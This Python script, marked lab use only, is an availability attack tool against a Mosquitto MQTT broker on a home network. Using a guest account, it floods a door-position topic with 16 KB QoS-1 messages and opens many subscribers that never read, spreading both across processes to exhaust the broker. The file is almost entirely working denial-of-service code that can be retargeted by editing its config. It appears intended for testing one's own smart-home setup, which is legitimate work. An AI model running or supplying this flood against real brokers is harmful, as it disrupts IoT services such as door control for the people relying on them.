#!/usr/bin/env python3
"""combined_flood.py — LAB USE ONLY. Runs on Mac, targets Pi mosquitto.

Combined availability tool (MQTT 3.1.1): a publish flood AND non-reading
subscribers running together, each fanned out across OS processes. For the
isolated single-vector versions see connection_exhaustion.py,
oversized_payload_flood.py, retained_message_flood.py and
slow_reader.py.

The `guest` account (household-guest role) is allowed exactly ONE publish topic
and ONE subscribe topic by scripts/dynsec-bootstrap.sh; the default ACL is deny.
  publish   -> smarthome/door/position
  subscribe -> smarthome/door/info
guest may subscribe to SUB_TOPIC but cannot publish to it, so the slow readers
are fed only by the real door device's (low-rate) info events, not by our flood.

Password (improvement #2): $MQTT_GUEST_PASSWORD or prompted; never stored.
Multiprocessing (improvement #1): separate publisher and subscriber processes.
Stats (improvement #4): per-process publish rate / subscribers held.
Preflight (improvement #3): one MQTT 3.1.1 CONNACK + SUBACK check. NOTE: 3.1.1
cannot confirm *publish* authorization (denied publishes are silently dropped).
"""

import getpass
import os
import signal
import ssl
import sys
import threading
import time
from multiprocessing import Event, Process

import paho.mqtt.client as mqtt

# ── CONFIG ──────────────────────────────────────────────────────────────
BROKER_IP        = "192.168.0.16"
HOSTNAME         = "pi5mqttserver.local"   # cert SAN covers this name and the IP
PORT             = 8883
USER             = "guest"
CA_FILE          = os.path.expanduser("~/mqtt-ca/ca.crt")

PUB_TOPIC        = "smarthome/door/position"   # guest: publishClientSend allowed
SUB_TOPIC        = "smarthome/door/info"       # guest: subscribe allowed

PUB_PROCS        = max(1, (os.cpu_count() or 4) // 2)   # publisher processes
PUB_PER_PROC     = 4                                    # publisher threads per process
PAYLOAD_SZ       = 16 * 1024                            # 16 KB per message
PUB_QOS          = 1

SUB_PROCS        = max(1, (os.cpu_count() or 4) // 2)   # subscriber-holding processes
SUBS_PER_PROC    = 50                                   # non-reading subscribers per process
SUB_QOS          = 1

KEEPALIVE        = 3600
STATS_INTERVAL   = 5


def get_password():
    return os.environ.get("MQTT_GUEST_PASSWORD") or \
        getpass.getpass(f"MQTT password for '{USER}': ")


def make_client(cid, password):
    """paho MQTT 3.1.1 client with TLS + auth."""
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                    client_id=cid, clean_session=True,
                    reconnect_on_failure=False)
    c.username_pw_set(USER, password)
    c.tls_set(ca_certs=CA_FILE, cert_reqs=ssl.CERT_REQUIRED)
    return c


# ── PREFLIGHT (verify-once, MQTT 3.1.1: CONNACK + SUBACK, publish noted) ──
def preflight(password, sub_topic, pub_topic):
    state = {"conn": None, "sub": None}
    ev = {"conn": threading.Event(), "sub": threading.Event()}

    def on_connect(client, userdata, flags, reason_code, properties):
        state["conn"] = reason_code
        ev["conn"].set()

    def on_subscribe(client, userdata, mid, reason_codes, properties):
        state["sub"] = reason_codes[0]
        ev["sub"].set()

    c = make_client("preflight", password)
    c.on_connect = on_connect
    c.on_subscribe = on_subscribe
    try:
        c.connect(HOSTNAME, PORT)
    except Exception as e:
        print(f"[preflight] FAILED to connect: {type(e).__name__}: {e}",
              file=sys.stderr, flush=True)
        return False
    c.loop_start()
    try:
        if not ev["conn"].wait(10):
            print("[preflight] no CONNACK within 10s", file=sys.stderr, flush=True)
            return False
        if state["conn"].is_failure:
            print(f"[preflight] authentication REFUSED: {state['conn']}",
                  file=sys.stderr, flush=True)
            return False
        print(f"[preflight] authenticated OK ({state['conn']}).",
              file=sys.stderr, flush=True)

        c.subscribe(sub_topic, qos=SUB_QOS)
        if not ev["sub"].wait(10):
            print(f"[preflight] no SUBACK for {sub_topic}", file=sys.stderr, flush=True)
            return False
        if state["sub"].is_failure:
            print(f"[preflight] NOT authorized to subscribe {sub_topic}: "
                  f"{state['sub']}", file=sys.stderr, flush=True)
            return False
        print(f"[preflight] subscribe {sub_topic} authorized ({state['sub']}).",
              file=sys.stderr, flush=True)
        print(f"[preflight] NOTE (MQTT 3.1.1): cannot confirm publish "
              f"authorization to {pub_topic}; denied publishes are silently "
              f"dropped. Relies on dynsec granting guest publishClientSend there.",
              file=sys.stderr, flush=True)
        return True
    finally:
        c.loop_stop()
        try:
            c.disconnect()
        except Exception:
            pass


# ── PUBLISHER ──────────────────────────────────────────────────────────
def _pub_worker(password, stop, stats, payload):
    c = None
    try:
        c = make_client("", password)
        c.connect(HOSTNAME, PORT, keepalive=KEEPALIVE)
        c.max_queued_messages_set(1000)
        c.loop_start()
        while not stop.is_set():
            c.publish(PUB_TOPIC, payload, qos=PUB_QOS)
            stats["ok"] += 1
            time.sleep(0.001)
    except Exception:
        stats["failed"] += 1
    finally:
        if c is not None:
            try:
                c.loop_stop()
                c.disconnect()
            except Exception:
                pass


def _run_pub(proc_index, password, stop):
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    payload = b"X" * PAYLOAD_SZ
    stats = [dict(ok=0, failed=0) for _ in range(PUB_PER_PROC)]
    for s in stats:
        threading.Thread(target=_pub_worker, args=(password, stop, s, payload),
                         daemon=True).start()
    print(f"[pub {proc_index}] {PUB_PER_PROC} publishers -> {PUB_TOPIC} "
          f"({PAYLOAD_SZ // 1024} KB, QoS {PUB_QOS}).", file=sys.stderr, flush=True)
    last_t, last_ok = time.monotonic(), 0
    while not stop.is_set():
        time.sleep(STATS_INTERVAL)
        ok = sum(s["ok"] for s in stats)
        f = sum(s["failed"] for s in stats)
        now = time.monotonic()
        dt = now - last_t
        rate = (ok - last_ok) / dt if dt > 0 else 0
        print(f"[pub {proc_index}] msgs={ok} failed={f} {rate:.0f} msg/s",
              file=sys.stderr, flush=True)
        last_t, last_ok = now, ok


# ── SLOW-READER SUBSCRIBERS (connect + subscribe, never read) ─────────────
def _run_sub(proc_index, password, stop):
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    clients = []
    for _ in range(SUBS_PER_PROC):
        if stop.is_set():
            break
        try:
            c = make_client("", password)
            c.connect(HOSTNAME, PORT, keepalive=KEEPALIVE)
            c.subscribe(SUB_TOPIC, qos=SUB_QOS)
            clients.append(c)       # no loop: subscription registered, never read
        except Exception as e:
            print(f"[sub {proc_index}] open error: {type(e).__name__}: {e}",
                  file=sys.stderr, flush=True)
    print(f"[sub {proc_index}] holding {len(clients)} non-reading subscribers on "
          f"{SUB_TOPIC}.", file=sys.stderr, flush=True)
    while not stop.is_set():
        time.sleep(STATS_INTERVAL)
    for c in clients:
        try:
            c.disconnect()
        except Exception:
            pass


# ── MAIN ────────────────────────────────────────────────────────────────
if __name__ == "__main__":
    password = get_password()

    print("=" * 50, file=sys.stderr, flush=True)
    print(f" Target : {BROKER_IP} (connecting as {HOSTNAME})", file=sys.stderr, flush=True)
    print(f" Pubs   : {PUB_PROCS} procs x {PUB_PER_PROC} -> {PUB_TOPIC} "
          f"({PAYLOAD_SZ // 1024} KB QoS {PUB_QOS})", file=sys.stderr, flush=True)
    print(f" Subs   : {SUB_PROCS} procs x {SUBS_PER_PROC} on {SUB_TOPIC} (never read)",
          file=sys.stderr, flush=True)
    print("=" * 50, file=sys.stderr, flush=True)

    if not preflight(password, SUB_TOPIC, PUB_TOPIC):
        print("[ABORT] Fix network / cert / credentials / ACLs.", file=sys.stderr, flush=True)
        sys.exit(1)

    stop = Event()
    procs = [Process(target=_run_sub, args=(i, password, stop)) for i in range(SUB_PROCS)]
    procs += [Process(target=_run_pub, args=(i, password, stop)) for i in range(PUB_PROCS)]
    for p in procs:
        p.start()
    print(f"[active] {SUB_PROCS} sub + {PUB_PROCS} pub processes up. Ctrl+C to stop.",
          file=sys.stderr, flush=True)
    try:
        while any(p.is_alive() for p in procs):
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[!] Stopping...", file=sys.stderr, flush=True)
        stop.set()
    for p in procs:
        p.join(timeout=10)
        if p.is_alive():
            p.terminate()
